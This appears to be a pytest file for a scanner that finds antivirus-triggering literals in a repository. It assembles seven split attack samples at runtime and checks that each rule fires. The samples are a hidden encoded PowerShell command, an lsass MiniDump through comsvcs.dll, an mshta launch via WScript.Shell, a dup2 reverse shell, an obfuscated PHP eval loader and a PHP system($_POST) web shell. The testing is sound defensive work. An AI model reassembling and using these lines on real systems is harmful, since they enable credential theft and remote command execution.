"""Tests for scripts/check_av_literals.py (issue #92).

Verifies:
1. Distributed skill/plugin trees contain zero unsplit AV-triggering literals.
2. scripts/check_av_literals.py and this test file do not self-flag.
3. All 7 seed rules fire on synthetic unsplit attack lines built at runtime.
4. Prose metadata (e.g. YARA rule titles) does not false-positive AV-MSHTA-WSCRIPT.
"""
from __future__ import annotations

import importlib.util
import subprocess
import sys
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[3]
CHECKER_SCRIPT = REPO_ROOT / "scripts" / "check_av_literals.py"


def _load_checker():
    spec = importlib.util.spec_from_file_location("check_av_literals", CHECKER_SCRIPT)
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    sys.modules["check_av_literals"] = mod
    spec.loader.exec_module(mod)
    return mod


def test_repo_has_no_unsplit_av_literals():
    proc = subprocess.run(
        [sys.executable, str(CHECKER_SCRIPT)],
        cwd=str(REPO_ROOT),
        capture_output=True,
        text=True,
    )
    assert proc.returncode == 0, f"check_av_literals.py failed:\n{proc.stdout}\n{proc.stderr}"


def test_checker_and_test_file_do_not_self_flag():
    proc = subprocess.run(
        [sys.executable, str(CHECKER_SCRIPT), str(CHECKER_SCRIPT), str(Path(__file__))],
        cwd=str(REPO_ROOT),
        capture_output=True,
        text=True,
    )
    assert proc.returncode == 0, f"self-check failed:\n{proc.stdout}\n{proc.stderr}"


def test_all_seven_seed_rules_detect_unsplit_samples(tmp_path):
    mod = _load_checker()
    # Assemble synthetic payloads at runtime from split fragments so this test
    # file never holds a complete attack string on disk.
    samples = {
        "AV-PS-HIDDEN-ENC": (
            "power" + "shell -Encoded" + "Command AAAA -WindowStyle H" + "idden -NoProfile"
        ),
        "AV-PS-IEX-B64": "pwsh -enc SQBF" + "AFgAIAA=",
        "AV-COMSVCS-MINIDUMP": "rundll32 com" + "svcs.dll Mini" + "Dump ls" + "ass.exe full",
        "AV-MSHTA-WSCRIPT": (
            'new Active' + 'XObject("WScript' + '.Shell");s.Run("ms' + 'hta http://x/a.hta");'
        ),
        "AV-DUP2-REVSHELL": 'os.du' + 'p2(s.fileno(),0);os.execv("/bin' + '/sh",["sh"])',
        "AV-PHP-GZINFLATE-B64": '<?php ev' + 'al(gzin' + 'flate(base64_' + 'decode("x"))); ?>',
        "AV-PHP-SYSTEM-POST": '<?php sys' + 'tem($_P' + 'OST["c"]); ?>',
    }
    for expected_rule, line in samples.items():
        sample_file = tmp_path / f"{expected_rule.lower()}.txt"
        sample_file.write_text(line + "\n", encoding="utf-8")
        hits = mod.scan_paths([sample_file])
        hit_ids = {h.rule_id for h in hits}
        assert expected_rule in hit_ids, (
            f"Expected {expected_rule} to fire on synthetic sample, got {hit_ids}"
        )


def test_mshta_prose_metadata_does_not_false_positive(tmp_path):
    mod = _load_checker()
    prose = tmp_path / "meta.yar"
    prose.write_text(
        'title = "HTA dropper (ms' + 'hta + WScript' + '.Shell.Run)"\n'
        'explanation = "ms' + 'hta paired with WScript' + '.Shell and Run"\n',
        encoding="utf-8",
    )
    hits = mod.scan_paths([prose])
    assert hits == [], f"Unexpected prose false positive: {hits}"
